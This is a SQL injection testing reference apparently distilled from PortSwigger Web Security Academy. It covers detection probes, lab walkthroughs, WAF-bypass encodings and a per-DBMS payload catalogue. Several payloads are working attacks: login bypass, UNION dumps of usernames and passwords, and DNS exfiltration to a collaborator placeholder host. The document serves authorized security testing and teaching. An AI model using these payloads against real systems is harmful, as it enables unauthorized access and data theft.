# SQL Injection

> Reference only — distilled from PortSwigger Web Security Academy learning pages. This file never grants authorization for any target. Test only systems you own or have explicit permission to test.

## Sources

- Topic page: https://portswigger.net/web-security/sql-injection
- UNION attacks: https://portswigger.net/web-security/sql-injection/union-attacks
- Blind SQL injection: https://portswigger.net/web-security/sql-injection/blind
- Examining the database: https://portswigger.net/web-security/sql-injection/examining-the-database (direct fetch failed, 429 — see Coverage; content corroborated by the cheat sheet and the official page excerpt returned by search)
- SQL injection cheat sheet: https://portswigger.net/web-security/sql-injection/cheat-sheet
- Obfuscating attacks using encodings: https://portswigger.net/web-security/essential-skills/obfuscating-attacks-using-encodings
- Lab pages consulted via official excerpts (see Test cases): conditional-errors, visible error-based, and XML filter-bypass labs.
- Date read: 2026-11-14.

## When and where to test

SQL injection lives anywhere controllable input reaches a SQL query unsafely. Test every entry point systematically: query-string parameters, POST body fields, cookies (notably analytics/tracking cookies), headers, JSON fields, and XML elements. PortSwigger's teaching contexts:

- `WHERE` clause of a `SELECT` — the most common location. Category/filter parameters, search, product lookup, user lookup.
- Login forms — username/password fields concatenated into a credential check. A logic-subversion win here is authentication bypass without a password.
- `UPDATE` statements — inside updated values or the `WHERE` clause. Treat with extra care: a careless always-true condition here can modify many rows.
- `INSERT` statements — inside inserted values.
- `SELECT` table or column names, and the `ORDER BY` clause — parameterized queries cannot cover these positions, so applications that build them from input need allowlists; test sort/order parameters and any field that selects a column or table.
- Second-order (stored) injection — input is stored safely, then later retrieved and built into a query unsafely. When a value you submit reappears in later functionality (profile fields, comments, stored preferences), re-test the read-back paths, not just the submission.
- JSON and XML contexts — input in JSON/XML bodies that is decoded server-side and then used in a query. These contexts also open encoding-based filter bypasses (see Bypass library).
- Blind contexts — no query results and no database errors in responses. Switch from UNION to conditional-response, conditional-error, time-delay, or out-of-band techniques depending on what signal the application leaks (content difference, error difference, timing difference, or none — OAST only).

Choose the technique by signal, in this order: visible results → UNION; content difference on a boolean → conditional responses; error difference only → conditional errors; no difference at all → time delays; asynchronous processing / no response signal → OAST. If verbose errors leak data, error-based extraction can shortcut blind enumeration.

## Detection probes

Run in order, minimal to deep. Capture a baseline response first (same request, benign value) and compare status, length, content markers, and timing on every probe. Confirm with a true/false pair — a single anomaly is not proof.

1. Single quote: append `'` to the value. Look for a database error, a 500, a generic error page, missing results, or any systematic change. If the app returns a verbose error, record the exact message — it may disclose the query, the DBMS, and the injection context.
2. Balanced quote: append `''` (two quotes). If the error from probe 1 disappears, the first quote broke query syntax and the second restored balance — strong injection signal.
3. Identity arithmetic (numeric contexts): submit a value and an equivalent expression (for example `1` vs `1+0`, or `2` vs `1+1`) and check the response matches the baseline for the equivalent value and differs for a different value.
4. Boolean pair: `OR 1=1` vs `OR 1=2` (or `AND '1'='1` vs `AND '1'='2` in string contexts, closing the quote and commenting the remainder as needed). Opposite outcomes on true vs false confirm the input reaches query logic. WARNING: prefer `AND`-based probes and narrow conditions on live targets; a bare `OR 1=1` can reach `UPDATE`/`DELETE` paths and alter data.
5. Valid-subquery probe (confirms SQL processing, and fingerprints Oracle): `'||(SELECT '')||'` vs `'||(SELECT '' FROM dual)||'` — if the `dual` form clears the error, the backend is probably Oracle, which requires `FROM` on every `SELECT`. A probe against a nonexistent table, `'||(SELECT '' FROM not-a-real-table)||'`, should error again, confirming SQL execution rather than a generic parser error.
6. Table-existence probe: `'||(SELECT '' FROM users WHERE ROWNUM = 1)||'` (Oracle) — no error suggests the table exists. Adapt per DBMS once fingerprinted.
7. UNION probe: `' UNION SELECT NULL--` (with `FROM DUAL` on Oracle), then the NULL ladder. A change from error to normal/extra-row response at the right column count confirms a visible UNION channel.
8. Time-delay probe: one unconditional delay payload for the suspected DBMS (see Payloads). A matching response-time increase confirms execution even when the response body never changes. Establish baseline timing first with several benign requests; run timing tests single-threaded.
9. OAST probe: one DNS-lookup payload against your own Collaborator-style subdomain. A lookup confirms execution in fully blind/asynchronous contexts where no other signal exists. Poll the collaborator; absence after a generous wait is not by itself proof of safety (egress may be blocked).

## Test cases

### 1. SQL injection vulnerability in WHERE clause allowing retrieval of hidden data — Apprentice

- Technique taught: breaking out of a quoted `WHERE` value and commenting out a visibility restriction (`released = 1`), so unreleased/hidden rows are returned.
- Steps: (a) Baseline: request a category filter and note the products shown. (b) Append `'` and observe an error/anomaly. (c) Inject `Gifts'--` (value + quote + comment) to drop the trailing `AND released = 1` condition; hidden products appear. (d) Stronger variant: `Gifts' OR 1=1--` returns all products in every category.
- Key payloads: `Gifts'--` ; `Gifts'+OR+1=1--` (URL-encoded form of `Gifts' OR 1=1--`).
- Confirm: response now contains rows that the baseline hid. On live targets, prefer the comment-only form over `OR 1=1` to limit blast radius.

### 2. SQL injection vulnerability allowing login bypass — Apprentice

- Technique taught: subverting application logic — commenting out the password check in a credential query.
- Steps: (a) Submit a known username with a wrong password to see the failure response. (b) Submit username `administrator'--` with a blank password. The trailing `' AND password = ''` becomes a comment, so the query only checks the username. (c) Observe login as `administrator`.
- Key payloads: username `administrator'--`, password blank.
- Confirm: authenticated session as the target account without its password. This is a logic win, not data extraction — record the session/role obtained, nothing more.

### 3. SQL injection attack, querying the database type and version on Oracle — Practitioner

- Technique taught: UNION-based fingerprinting on Oracle; every `SELECT` needs `FROM`, using the built-in `dual` table and the `v$version` view.
- Steps: (a) Determine column count with the ORDER BY / UNION NULL ladder using `FROM DUAL` (e.g. `' UNION SELECT NULL FROM DUAL--`). (b) Find a string-compatible column with the `'a'` ladder. (c) Inject the version query into the string column: `' UNION SELECT BANNER, NULL FROM v$version--` (column positions per the ladders). Alternative: `SELECT version FROM v$instance`.
- Key payloads: `' UNION SELECT NULL FROM DUAL--` ; `' UNION SELECT BANNER, NULL FROM v$version--` ; `SELECT version FROM v$instance`.
- Confirm: a version/banner string renders in the response. A working Oracle-only form also fingerprints the DBMS.

### 4. SQL injection attack, querying the database type and version on MySQL and Microsoft — Practitioner

- Technique taught: version fingerprinting where `@@version` works for both MySQL and Microsoft SQL Server; comment-syntax differences separate them (MySQL `--` needs a trailing space; `#` also comments on MySQL).
- Steps: (a) Column-count and string-column ladders as in test case 3, without `FROM DUAL`. (b) Inject `' UNION SELECT @@version, NULL--` (adapt column count/positions). (c) If `--` misbehaves, try the `#` comment form: `' UNION SELECT @@version, NULL#`. Read the returned string: vendor/build text identifies MySQL vs Microsoft.
- Key payloads: `' UNION SELECT @@version--` ; `' UNION SELECT @@version, NULL#` ; `SELECT @@version`.
- Confirm: version string in the response. Note which comment form worked — it is itself a fingerprint signal.

### 5. SQL injection attack, listing the database contents on non-Oracle databases — Practitioner

- Technique taught: enumerating schema via `information_schema` (Microsoft, PostgreSQL, MySQL), then drilling from tables to columns.
- Steps: (a) Fingerprint the DBMS with a version probe (e.g. `version()` succeeding points to PostgreSQL). (b) List tables: `' UNION SELECT table_name, NULL FROM information_schema.tables--`. Filter noise by excluding system schemas where useful (e.g. `WHERE table_schema NOT IN ('information_schema','pg_catalog')` on PostgreSQL). (c) For the interesting table, list columns: `' UNION SELECT column_name, NULL FROM information_schema.columns WHERE table_name = 'users_xxxx'--`. (d) Read the target columns with a UNION SELECT over the discovered table.
- Key payloads: `SELECT * FROM information_schema.tables` ; `SELECT * FROM information_schema.columns WHERE table_name = 'TABLE-NAME-HERE'`.
- Confirm: table and column names render. Enumerate schema only as far as needed to prove access; do not dump whole tables on live targets.

### 6. SQL injection attack, listing the database contents on Oracle — Practitioner

- Technique taught: Oracle schema enumeration without `information_schema`, using `all_tables` and `all_tab_columns`; table names are conventionally uppercase.
- Steps: (a) Confirm Oracle via the `dual`/`v$version` behavior. (b) List tables: `' UNION SELECT table_name, NULL FROM all_tables--`. (c) List columns: `' UNION SELECT column_name, NULL FROM all_tab_columns WHERE table_name = 'USERS'--` (use the exact discovered name/case). (d) Extract target columns via UNION.
- Key payloads: `SELECT * FROM all_tables` ; `SELECT * FROM all_tab_columns WHERE table_name = 'TABLE-NAME-HERE'`.
- Confirm: Oracle dictionary rows render in the response.

### 7. SQL injection UNION attack, determining the number of columns returned by the query — Practitioner

- Technique taught: two column-count methods — ORDER BY index escalation and the UNION NULL ladder.
- Steps: (a) ORDER BY method: submit `' ORDER BY 1--`, `' ORDER BY 2--`, … until the response changes (error, generic error, or empty results). The last working index is the column count. (b) NULL-ladder method: `' UNION SELECT NULL--`, `' UNION SELECT NULL,NULL--`, … until the error clears / an extra row appears. `NULL` is convertible to every common type, so type mismatches do not mask the count. (c) On Oracle add `FROM DUAL` to every UNION probe. (d) If NULL rows render identically to errors, fall back to the ORDER BY method.
- Key payloads: `' ORDER BY 1--` ; `' UNION SELECT NULL,NULL,NULL--` ; `' UNION SELECT NULL FROM DUAL--`.
- Confirm: a sharp behavioral boundary at one count, reproducible across both methods where possible. Error strings to watch for include ORDER BY position out of range and UNION equal-expressions errors.

### 8. SQL injection UNION attack, finding a column containing text — Practitioner

- Technique taught: probing each column in turn with a string literal to find string-compatible columns for data retrieval.
- Steps: (a) Fix the column count from test case 7. (b) Submit the `'a'` ladder: `' UNION SELECT 'a',NULL,NULL,NULL--`, then move `'a'` one position right per request. (c) A conversion error (e.g. varchar-to-int) means that column cannot hold string data; no error plus the injected string appearing in the response means the column is usable. (d) Use only string-compatible columns for subsequent extraction.
- Key payloads: `' UNION SELECT 'a',NULL,NULL,NULL--` (rotate `'a'` through positions).
- Confirm: at least one column echoes the marker string without error.

### 9. SQL injection UNION attack, retrieving data from other tables — Practitioner

- Technique taught: appending a second `SELECT` over another table once count and string columns are known.
- Steps: (a) Complete test cases 7–8. (b) Learn/confirm table and column names via test cases 5–6 (never rely on guessing alone on live targets). (c) Inject `' UNION SELECT username, password FROM users--`, placing each field in a string-compatible column. (d) Read credentials/rows from the response.
- Key payloads: `' UNION SELECT username, password FROM users--`.
- Confirm: rows from the second table render. On live targets, prove with a single row / a count, not a full dump.

### 10. SQL injection UNION attack, retrieving multiple values in a single column — Practitioner

- Technique taught: concatenating several values into one output column with a separator, when only one string column is available.
- Steps: (a) Confirm only one usable string column. (b) Concatenate with the DBMS operator: Oracle/PostgreSQL `||`, Microsoft `+`, MySQL `CONCAT()` or adjacent-string form. (c) Include a distinctive separator (e.g. `~`) so values stay separable: `' UNION SELECT username || '~' || password FROM users--` (Oracle form).
- Key payloads: Oracle `' UNION SELECT username || '~' || password FROM users--` ; Microsoft `' UNION SELECT username + '~' + password FROM users--` ; MySQL `' UNION SELECT CONCAT(username,'~',password) FROM users--`.
- Confirm: combined `username~password` rows render in the single column.

### 11. Blind SQL injection with conditional responses — Practitioner

- Technique taught: boolean inference through a content oracle — typically a tracking cookie whose query result toggles a "Welcome back" marker.
- Steps: (a) Baseline: valid `TrackingId` shows the marker; invalid/unknown value does not. (b) Confirm the boolean oracle: `xyz' AND '1'='1` (marker present) vs `xyz' AND '1'='2` (marker absent). (c) Extract one character at a time with `SUBSTRING`/`SUBSTR` comparisons, bisecting with `>` before pinning with `=`: `xyz' AND SUBSTRING((SELECT Password FROM Users WHERE Username = 'Administrator'), 1, 1) > 'm`. (d) Automate position-by-position; first determine length if the app supports a length probe, otherwise enumerate until no character matches.
- Key payloads: `xyz' AND '1'='1` ; `xyz' AND '1'='2` ; `xyz' AND SUBSTRING((SELECT Password FROM Users WHERE Username = 'Administrator'), 1, 1) = 's`.
- Confirm: the marker toggles exactly with the truth of injected conditions, and the recovered value verifies (e.g. logs in, in a lab). On live targets, extract the minimum needed to prove the finding and stop.

### 12. Blind SQL injection with conditional errors — Practitioner

- Technique taught: boolean inference through an error oracle using `CASE WHEN … THEN <error> ELSE <benign> END`, when response content does not vary with query results.
- Steps: (a) Differential: `TrackingId=xyz'` errors; `TrackingId=xyz''` does not. (b) Confirm SQL processing + Oracle: `xyz'||(SELECT '')||'` still errors; `xyz'||(SELECT '' FROM dual)||'` clears it; `xyz'||(SELECT '' FROM not-a-real-table)||'` errors again. (c) Confirm the target table exists: `xyz'||(SELECT '' FROM users WHERE ROWNUM = 1)||'`. (d) Establish the conditional-error primitive: `xyz'||(SELECT CASE WHEN (1=1) THEN TO_CHAR(1/0) ELSE '' END FROM dual)||'` errors, the `1=2` form does not. (e) Enumerate length then characters: `xyz'||(SELECT CASE WHEN LENGTH(password)>1 THEN to_char(1/0) ELSE '' END FROM users WHERE username='administrator')||'`, then `SUBSTR(password,N,1)='c'` variants via Intruder-style automation.
- Key payloads: `xyz' AND (SELECT CASE WHEN (1=2) THEN 1/0 ELSE 'a' END)='a` ; `xyz' AND (SELECT CASE WHEN (Username = 'Administrator' AND SUBSTRING(Password, 1, 1) > 'm') THEN 1/0 ELSE 'a' END FROM Users)='a` ; Oracle `SELECT CASE WHEN (YOUR-CONDITION-HERE) THEN TO_CHAR(1/0) ELSE NULL END FROM dual`.
- Confirm: errors appear exactly when the injected condition is true. Use the per-DBMS conditional-error forms in Payloads once fingerprinted.

### 13. Visible error-based SQL injection — Practitioner

- Technique taught: turning verbose database errors into a data channel with `CAST()` type-conversion errors (PostgreSQL in the lab), including working around a character limit.
- Steps: (a) Append `'` to `TrackingId`; observe a verbose error disclosing the full query (`SELECT * FROM tracking WHERE id = '…'`) and the unclosed-string position — this reveals the exact injection context. (b) Comment out the remainder: `TrackingId=<value>'--` and confirm the error clears. (c) Add a `CAST` subquery: a bare `AND CAST((SELECT 1) AS int)` errors with "argument of AND must be type boolean" — fix by making a comparison: `AND 1=CAST((SELECT 1) AS int)`. (d) Target a real column with `LIMIT 1` (a multi-row subquery errors): `' AND 1=CAST((SELECT username FROM users LIMIT 1) AS int)--`. The error quotes the value: `ERROR: invalid input syntax for type integer: "administrator"`. (e) Repeat for the password. (f) If the query appears truncated (character limit on the cookie), shorten the payload — drop the original cookie value / minimize the prefix so the comment terminator survives.
- Key payloads: `TrackingId=<value>'` ; `TrackingId=<value>'--` ; `' AND 1=CAST((SELECT username FROM users LIMIT 1) AS int)--` ; `' AND 1=CAST((SELECT password FROM users LIMIT 1) AS int)--` ; generic `CAST((SELECT example_column FROM example_table) AS int)`.
- Confirm: error messages quote the extracted values verbatim. Also record the verbose-error disclosure itself as a finding: full-query disclosure materially eases exploitation.

### 14. Blind SQL injection with time delays — Practitioner

- Technique taught: unconditional time-delay confirmation when neither content nor errors differ.
- Steps: (a) Measure baseline response time over several benign requests. (b) Send one delay payload for the suspected DBMS (e.g. MSSQL `'; WAITFOR DELAY '0:0:10'--`, MySQL `SLEEP(10)`, PostgreSQL `pg_sleep(10)`, Oracle `dbms_pipe.receive_message(('a'),10)`), adapted to the injection context (quote/terminator as needed). (c) Confirm a ~10s increase, repeatable. (d) If no delay, try the other DBMS forms before concluding — the wrong dialect silently does nothing.
- Key payloads: see Payloads, Time delays. MSSQL pair for context: `'; IF (1=2) WAITFOR DELAY '0:0:10'--` (no delay) vs `'; IF (1=1) WAITFOR DELAY '0:0:10'--` (delay).
- Confirm: repeatable, payload-dependent delay. Run timing probes single-threaded and allow for network jitter; re-baseline if the app is slow.

### 15. Blind SQL injection with time delays and information retrieval — Practitioner

- Technique taught: conditional delays as a boolean oracle for character-by-character extraction.
- Steps: (a) Confirm unconditional delays (test case 14) and fingerprint the DBMS. (b) Build the conditional form per DBMS (cheat-sheet forms in Payloads), e.g. MSSQL: `'; IF (SELECT COUNT(Username) FROM Users WHERE Username = 'Administrator' AND SUBSTRING(Password, 1, 1) > 'm') = 1 WAITFOR DELAY '0:0:10'--`. (c) Verify with known-true / known-false conditions before enumerating. (d) Enumerate length, then each character, automating with a single-threaded attack and timing-based grep; keep delays modest (a few seconds) to limit request time while staying above jitter.
- Key payloads: Oracle `SELECT CASE WHEN (YOUR-CONDITION-HERE) THEN 'a'||dbms_pipe.receive_message(('a'),10) ELSE NULL END FROM dual` ; Microsoft `IF (YOUR-CONDITION-HERE) WAITFOR DELAY '0:0:10'` ; PostgreSQL `SELECT CASE WHEN (YOUR-CONDITION-HERE) THEN pg_sleep(10) ELSE pg_sleep(0) END` ; MySQL `SELECT IF(YOUR-CONDITION-HERE,SLEEP(10),'a')`.
- Confirm: delay occurs exactly when the condition holds. Minimize total requests (bisect with `>`/`<` where possible).

### 16. Blind SQL injection with out-of-band interaction — Practitioner

- Technique taught: OAST detection — forcing the database to perform a DNS lookup to a collaborator subdomain you control, for asynchronous/blind contexts with no response signal.
- Steps: (a) Generate a unique collaborator subdomain. (b) Send a DNS-lookup payload for the suspected DBMS (MSSQL example: `'; exec master..xp_dirtree '//<subdomain>/a'--`). (c) Poll the collaborator for the lookup. (d) If nothing arrives, try the other DBMS forms and check whether egress/DNS is plausibly blocked before ruling the channel out.
- Key payloads: Microsoft `exec master..xp_dirtree '//BURP-COLLABORATOR-SUBDOMAIN/a'` ; Oracle XXE form and `SELECT UTL_INADDR.get_host_address('BURP-COLLABORATOR-SUBDOMAIN')` (see Payloads for privilege/patch caveats) ; PostgreSQL `copy (SELECT '') to program 'nslookup BURP-COLLABORATOR-SUBDOMAIN'` ; MySQL (Windows only) `LOAD_FILE('\\\\BURP-COLLABORATOR-SUBDOMAIN\\a')`.
- Confirm: a DNS interaction arrives at your collaborator tied to the payload. This alone proves server-side SQL execution reaching the network layer.

### 17. Blind SQL injection with out-of-band data exfiltration — Practitioner

- Technique taught: placing query results inside the exfiltrated subdomain so data arrives via the DNS channel itself.
- Steps: (a) Confirm plain OOB interaction first (test case 16). (b) Embed the target query in the lookup hostname per DBMS (MSSQL example: `'; declare @p varchar(1024);set @p=(SELECT password FROM users WHERE username='Administrator');exec('master..xp_dirtree "//'+@p+'.<subdomain>/a"')--`). (c) Poll the collaborator; the captured hostname contains the value (e.g. `S3cure.<subdomain>`). (d) Keep exfiltrated values short and targeted — one field, one row.
- Key payloads: see Payloads, DNS lookup with data exfiltration (Oracle `EXTRACTVALUE`/XML, Microsoft `xp_dirtree` with variable, PostgreSQL plpgsql function + `nslookup`, MySQL Windows-only `INTO OUTFILE`).
- Confirm: the collaborator log shows the data-bearing hostname. On live targets, exfiltrate only the minimum proof value and only to infrastructure you control.

### 18. SQL injection with filter bypass via XML encoding — Practitioner

- Technique taught: defeating a keyword-blocking WAF by XML-entity-encoding the payload, exploiting the decode gap between the filter (sees encoded bytes) and the server (decodes before the SQL interpreter). Injection point is the XML stock-check feature (`POST /product/stock`, `productId`/`storeId`).
- Steps: (a) Observe the stock-check request sends XML; send it to Repeater. (b) Probe `storeId` for evaluation (numeric/arithmetic behavior); then try a plain UNION payload and observe the block ("attack detected"/403-style response). (c) Obfuscate with XML entities — encode the payload (or at minimum the blocked keywords) via Hackvertor `dec_entities`/`hex_entities`, e.g. wrapping: `<storeId><@hex_entities>1 UNION SELECT NULL</@hex_entities></storeId>`. A normal response now indicates the WAF is bypassed. (d) Deduce the query returns a single column (more columns → `0 units`/error). (e) Concatenate credentials into the one column, encoded: `<storeId><@hex_entities>1 UNION SELECT username || '~' || password FROM users</@hex_entities></storeId>`. Minimal-encoding variant from the teaching pages: encode just one letter, e.g. `<storeId>999 &#x53;ELECT * FROM information_schema.tables</storeId>` (`&#x53;` = `S`).
- Key payloads: `<storeId>999 &#x53;ELECT * FROM information_schema.tables</storeId>` ; `1 UNION SELECT username || '~' || password FROM users` (XML-entity-encoded in full when sent).
- Confirm: encoded payloads return data/rows while identical plaintext payloads are blocked. Record both the block and the bypass responses as evidence of the decode discrepancy.

## Bypass library

Grouped by the defense each bypass defeats. Every entry states the condition it defeats and the variant to try. All techniques below come from the cheat sheet's "Bypassing filters" section and the "Obfuscating attacks using encodings" page.

### Keyword blocklist (case-sensitive match on `SELECT`, `UNION`, etc.)

- Condition: filter blocks one exact casing of a keyword. Bypass: vary case — SQL keywords are case-insensitive. Variant: `SeLeCT` for `SELECT`.
- Condition: filter matches keywords surrounded by spaces. Bypass: replace whitespace with inline comments. Variant: `SELECT/**/username/**/FROM/**/users`.
- Condition: MySQL keyword filter. Bypass: versioned comments, which MySQL executes but filters often treat as comments. Variant: `/*!SELECT*/` executes as `SELECT`.

### WAF / filter that inspects raw bytes but the backend decodes (decode discrepancy)

- Condition: filter under-decodes URL input relative to the backend. Bypass: URL-encode blocked keywords/characters. Variant: `SELECT` → `%53%45%4C%45%43%54`.
- Condition: filter decodes once, backend decodes twice. Bypass: double URL-encode (encode the `%` itself as `%25`). Variant: `%253C…` forms; only works where the backend performs the second decode.
- Condition: filter inspects XML/HTML raw text, server parses entities before use. Bypass: XML/HTML numeric entities, decimal or hex. Variants: `&#x53;ELECT` (hex, one letter), `&#83;ELECT` (decimal), or the whole payload entity-encoded (`dec_entities`/`hex_entities` in Hackvertor). This is the test case 18 primitive.
- Condition: filter misses entity code points with padding. Bypass: leading zeros in decimal/hex references. Variant: `&#00000000000058;` for `:`. Same idea applies to ES6 unicode escapes with leading zeros.
- Condition: filter inspects JavaScript/string contexts literally. Bypass: unicode escapes `\uXXXX` / `\u{...}`, hex escapes `\xXX`, octal escapes `\NNN`. Variants: `\u0061lert(1)`, `\x61lert`, `\141lert(1)`. For SQL specifically, `0x53454c454354` may decode to `SELECT` in some contexts.
- Condition: filter blocks a keyword string but the database can build it dynamically. Bypass: `CHAR()` construction. Variant: `CHAR(83)+CHAR(69)+CHAR(76)+CHAR(69)+CHAR(67)+CHAR(84)` builds `SELECT` at execution time. `CHAR(83)` and `CHAR(0x53)` both yield `S`.
- Condition: single encoding layer is normalized by the filter. Bypass: stack encodings in the order the target decodes them (e.g. HTML-decode producing a unicode escape that is then decoded again). Only attempt when you can infer the decode order from observed behavior; otherwise results are unpredictable.

### Comment / terminator handling differences

- Condition: trailing query breaks the injection. Bypass: comment out the remainder with the DBMS-correct terminator. Oracle/Microsoft/PostgreSQL: `--comment` / `--`. MySQL: `-- ` (double dash MUST be followed by a space), `#comment`, or `/*comment*/`. Microsoft/PostgreSQL also accept `/*comment*/`.
- Condition: `--` without trailing space fails on MySQL. Bypass: use `-- ` with a space, `--+` in URL encoding (the `+` decodes to a space), or `#`.

### DBMS structural requirements (not filters, but they block naive payloads)

- Condition: Oracle rejects `SELECT` without `FROM`. Bypass: always add `FROM DUAL` in injected selects, including NULL ladders and `CASE` probes.
- Condition: Oracle rejects batched/stacked queries. Bypass: do not use `;`-separated second queries on Oracle; use single-statement conditional forms (`CASE`, `EXTRACTVALUE`, `UTL_INADDR`) instead.
- Condition: MySQL usually rejects batched queries via most APIs. Bypass: prefer single-statement forms; stacked queries only occasionally work (certain PHP/Python APIs) — treat as a fallback, not the plan.
- Condition: UNION type mismatch masks the column count. Bypass: use `NULL` placeholders first (convertible to all common types), then probe string compatibility column by column.

### Response / length constraints

- Condition: verbose-error extraction hits a character limit that truncates the payload (visible error-based lab). Bypass: shorten the payload — drop the original cookie value, minimize the prefix, keep the comment terminator inside the limit.
- Condition: filter blocks the quote character itself in XML input. Bypass: entity-encode the quote (`&#39;` / `&#x27;`) so the XML parser restores it after the filter has passed the request.

## Payloads

Grouped by function. Adapt quote/terminator to the injection context (string vs numeric, comment style per DBMS). `YOUR-CONDITION-HERE` / `YOUR-QUERY-HERE` are placeholders from the cheat sheet.

### Hidden data / logic subversion

- `Gifts'--`
- `Gifts' OR 1=1--`
- Username `administrator'--` + blank password
- `' UNION SELECT username, password FROM users--`

### UNION probes

- `' ORDER BY 1--` (increment until error/empty)
- `' UNION SELECT NULL--` ; `' UNION SELECT NULL,NULL--` ; `' UNION SELECT NULL,NULL,NULL--` (extend ladder)
- Oracle: `' UNION SELECT NULL FROM DUAL--`
- `' UNION SELECT 'a',NULL,NULL,NULL--` (rotate `'a'` through columns)
- `' UNION SELECT username, password FROM users--`
- Single column: `' UNION SELECT username || '~' || password FROM users--` (Oracle/PostgreSQL); Microsoft `+`; MySQL `CONCAT(username,'~',password)`

### String concatenation (cheat sheet)

- Oracle: `'foo'||'bar'`
- Microsoft: `'foo'+'bar'`
- PostgreSQL: `'foo'||'bar'`
- MySQL: `'foo' 'bar'` (space-separated) or `CONCAT('foo','bar')`

### Substring (1-based offset; each example returns `ba` from `foobar`)

- Oracle: `SUBSTR('foobar', 4, 2)`
- Microsoft: `SUBSTRING('foobar', 4, 2)`
- PostgreSQL: `SUBSTRING('foobar', 4, 2)`
- MySQL: `SUBSTRING('foobar', 4, 2)`

### Comments

- Oracle: `--comment`
- Microsoft: `--comment`, `/*comment*/`
- PostgreSQL: `--comment`, `/*comment*/`
- MySQL: `#comment`, `-- comment` (space required), `/*comment*/`

### Database version

- Oracle: `SELECT banner FROM v$version` ; `SELECT version FROM v$instance` ; `SELECT * FROM v$version`
- Microsoft: `SELECT @@version`
- PostgreSQL: `SELECT version()`
- MySQL: `SELECT @@version`
- UNION wrapper example: `' UNION SELECT @@version--`

### Database contents

- Oracle: `SELECT * FROM all_tables` ; `SELECT * FROM all_tab_columns WHERE table_name = 'TABLE-NAME-HERE'`
- Microsoft: `SELECT * FROM information_schema.tables` ; `SELECT * FROM information_schema.columns WHERE table_name = 'TABLE-NAME-HERE'`
- PostgreSQL: `SELECT * FROM information_schema.tables` ; `SELECT * FROM information_schema.columns WHERE table_name = 'TABLE-NAME-HERE'`
- MySQL: `SELECT * FROM information_schema.tables` ; `SELECT * FROM information_schema.columns WHERE table_name = 'TABLE-NAME-HERE'`

### Blind boolean (conditional responses)

- `xyz' AND '1'='1` / `xyz' AND '1'='2`
- `xyz' AND SUBSTRING((SELECT Password FROM Users WHERE Username = 'Administrator'), 1, 1) > 'm`
- `xyz' AND SUBSTRING((SELECT Password FROM Users WHERE Username = 'Administrator'), 1, 1) = 's`

### Conditional errors

- Oracle: `SELECT CASE WHEN (YOUR-CONDITION-HERE) THEN TO_CHAR(1/0) ELSE NULL END FROM dual`
- Microsoft: `SELECT CASE WHEN (YOUR-CONDITION-HERE) THEN 1/0 ELSE NULL END`
- PostgreSQL: `1 = (SELECT CASE WHEN (YOUR-CONDITION-HERE) THEN 1/(SELECT 0) ELSE NULL END)`
- MySQL: `SELECT IF(YOUR-CONDITION-HERE,(SELECT table_name FROM information_schema.tables),'a')`
- Cookie-form examples: `xyz' AND (SELECT CASE WHEN (1=2) THEN 1/0 ELSE 'a' END)='a` ; `xyz' AND (SELECT CASE WHEN (1=1) THEN 1/0 ELSE 'a' END)='a`
- Oracle cookie-form: `xyz'||(SELECT CASE WHEN (1=1) THEN TO_CHAR(1/0) ELSE '' END FROM dual)||'`
- Oracle table probe: `xyz'||(SELECT '' FROM users WHERE ROWNUM = 1)||'`

### Error-based (verbose errors leak data)

- Microsoft: `SELECT 'foo' WHERE 1 = (SELECT 'secret')` → conversion error quoting the value
- PostgreSQL: `SELECT CAST((SELECT password FROM users LIMIT 1) AS int)` → `invalid input syntax for integer: "secret"`
- MySQL: `SELECT 'foo' WHERE 1=1 AND EXTRACTVALUE(1, CONCAT(0x5c, (SELECT 'secret')))` → XPATH syntax error quoting the value
- Generic: `CAST((SELECT example_column FROM example_table) AS int)`
- Cookie-form: `' AND 1=CAST((SELECT username FROM users LIMIT 1) AS int)--`

### Batched (stacked) queries

- Oracle: does not support batched queries.
- Microsoft: `QUERY-1-HERE; QUERY-2-HERE` (also space-separated form per cheat sheet)
- PostgreSQL: `QUERY-1-HERE; QUERY-2-HERE`
- MySQL: `QUERY-1-HERE; QUERY-2-HERE` (typically unavailable via most APIs; occasionally possible with certain PHP/Python APIs)

### Time delays (unconditional, 10 seconds)

- Oracle: `dbms_pipe.receive_message(('a'),10)`
- Microsoft: `WAITFOR DELAY '0:0:10'`
- PostgreSQL: `SELECT pg_sleep(10)`
- MySQL: `SELECT SLEEP(10)`

### Conditional time delays

- Oracle: `SELECT CASE WHEN (YOUR-CONDITION-HERE) THEN 'a'||dbms_pipe.receive_message(('a'),10) ELSE NULL END FROM dual`
- Microsoft: `IF (YOUR-CONDITION-HERE) WAITFOR DELAY '0:0:10'`
- PostgreSQL: `SELECT CASE WHEN (YOUR-CONDITION-HERE) THEN pg_sleep(10) ELSE pg_sleep(0) END`
- MySQL: `SELECT IF(YOUR-CONDITION-HERE,SLEEP(10),'a')`
- MSSQL extraction form: `'; IF (SELECT COUNT(Username) FROM Users WHERE Username = 'Administrator' AND SUBSTRING(Password, 1, 1) > 'm') = 1 WAITFOR DELAY '0:0:10'--`

### DNS lookup (OOB interaction; use your own collaborator subdomain)

- Oracle (XXE; patched on current installs, unpatched only): `SELECT EXTRACTVALUE(xmltype('<?xml version="1.0" encoding="UTF-8"?><!DOCTYPE root [ <!ENTITY % remote SYSTEM "http://BURP-COLLABORATOR-SUBDOMAIN/"> %remote;]>'),'/l') FROM dual`
- Oracle (patched installs, elevated privileges required): `SELECT UTL_INADDR.get_host_address('BURP-COLLABORATOR-SUBDOMAIN')`
- Microsoft: `exec master..xp_dirtree '//BURP-COLLABORATOR-SUBDOMAIN/a'`
- PostgreSQL: `copy (SELECT '') to program 'nslookup BURP-COLLABORATOR-SUBDOMAIN'`
- MySQL (Windows only): `LOAD_FILE('\\\\BURP-COLLABORATOR-SUBDOMAIN\\a')` ; `SELECT ... INTO OUTFILE '\\\\BURP-COLLABORATOR-SUBDOMAIN\a'`

### DNS lookup with data exfiltration

- Oracle: `SELECT EXTRACTVALUE(xmltype('<?xml version="1.0" encoding="UTF-8"?><!DOCTYPE root [ <!ENTITY % remote SYSTEM "http://'||(SELECT YOUR-QUERY-HERE)||'.BURP-COLLABORATOR-SUBDOMAIN/"> %remote;]>'),'/l') FROM dual`
- Microsoft: `declare @p varchar(1024);set @p=(SELECT YOUR-QUERY-HERE);exec('master..xp_dirtree "//'+@p+'.BURP-COLLABORATOR-SUBDOMAIN/a"')`
- PostgreSQL: plpgsql function building `copy (SELECT '') to program 'nslookup '||p||'.BURP-COLLABORATOR-SUBDOMAIN'` from `SELECT YOUR-QUERY-HERE`, then `SELECT f();` (full function body on the cheat sheet)
